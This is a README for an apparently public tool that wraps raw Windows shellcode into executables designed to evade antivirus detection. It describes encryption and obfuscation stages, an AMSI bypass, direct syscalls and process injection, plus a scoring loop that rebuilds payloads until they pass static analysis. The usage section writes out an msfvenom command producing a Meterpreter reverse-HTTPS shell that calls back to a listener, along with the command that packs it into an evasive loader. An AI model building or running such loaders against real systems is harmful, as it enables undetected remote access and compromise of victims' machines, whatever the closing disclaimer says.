# Shellcode Evasion Framework (SEF)
A pipeline-based framework designed to transform raw Windows shellcode into evasive executables. It automates the process of encryption, obfuscation, payload delivery, and quantitative evaluation against static analysis detection.

## Architecture
The framework operates as a four-stage pipeline:
![Architecture diagram](Architecture_diagram.jpg)

- Module 1 (Template Engine): Parses raw shellcode, detects architecture (x86/x64), and generates an Intermediate Representation (IR).

- Module 2 (Transform & Obfuscation): Applies rolling XOR, AES-CBC encryption, chunk splitting with per-chunk HKDF keys, null-byte escaping, and entropy reduction (decoy interleaving).

- Module 3 (Loader Generator): Generates C source code integrating AMSI bypass, Direct Syscalls (Hell's Gate), and process injection techniques. Compiles the source into a Windows executable.

- Module 4 (Verifier): Performs static analysis (PE headers, IAT, entropy, strings) on the generated executable. Calculates an Evasion Score and triggers a feedback loop to rebuild the payload if the score falls below a specified threshold.


## Prerequisites
The environment requires the following tools:

- Python 3.10 or higher.

- MinGW-w64 (Cross-compiler for Windows executables).

- Metasploit Framework (Optional, for generating test shellcode).

On Debian-based Linux (Kali Linux), install the required system packages with:

```bash
sudo apt update
sudo apt install -y mingw-w64 build-essential libyara-dev python3-dev python3-venv
Installation
```
### Clone the repository and install the Python dependencies:

```bash
git clone https://github.com/DoanTien09/shellcode_evasion_framework.git
cd shellcode-evasion-framework
```
### Create and activate a virtual environment:

```bash
python3 -m venv venv
source venv/bin/activate
```
### Install the framework and its dependencies. The -e flag installs the sef command-line tool into the environment:

```bash
pip install --upgrade pip
pip install -r requirements.txt
pip install -e .
```
## Usage
### 1. Generate Shellcode
Use msfvenom to create a raw payload. The EXITFUNC=thread parameter is required to ensure the loader process can perform memory cleanup after execution.
Example

``` bash
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=192.168.56.10 LPORT=443 EXITFUNC=thread -f raw -o /tmp/payload.bin
``` 
### 2. Execute the Framework
Run the framework by passing the path to the raw shellcode:

```bash
sef --shellcode /tmp/payload.bin --threshold 90
```
Command options:

- --shellcode or -s: Path to the raw .bin file.

- --threshold or -t: Minimum Evasion Score (0-100) required to accept the loader. Default is 90.

- --arch or -a: Target architecture (x64, x86, auto). Default is auto.

- --max-iter or -m: Maximum number of rebuild iterations if the score is below the threshold. Default is 3.

### 3. Output
Upon completion, the framework generates the following files:

- output/loaders/: Contains the final evasive executable (loader_full_<arch>_<uuid>.exe) and the generated C source code.

- output/reports/: Contains a JSON file (report_<timestamp>.json) detailing the Evasion Score, static analysis results, and iteration history.

## Disclaimer
This tool is developed for academic research and authorized security assessments. Do not use it on systems without explicit permission. The generated executables contain active shellcode and should only be executed within isolated Virtual Machine environments.

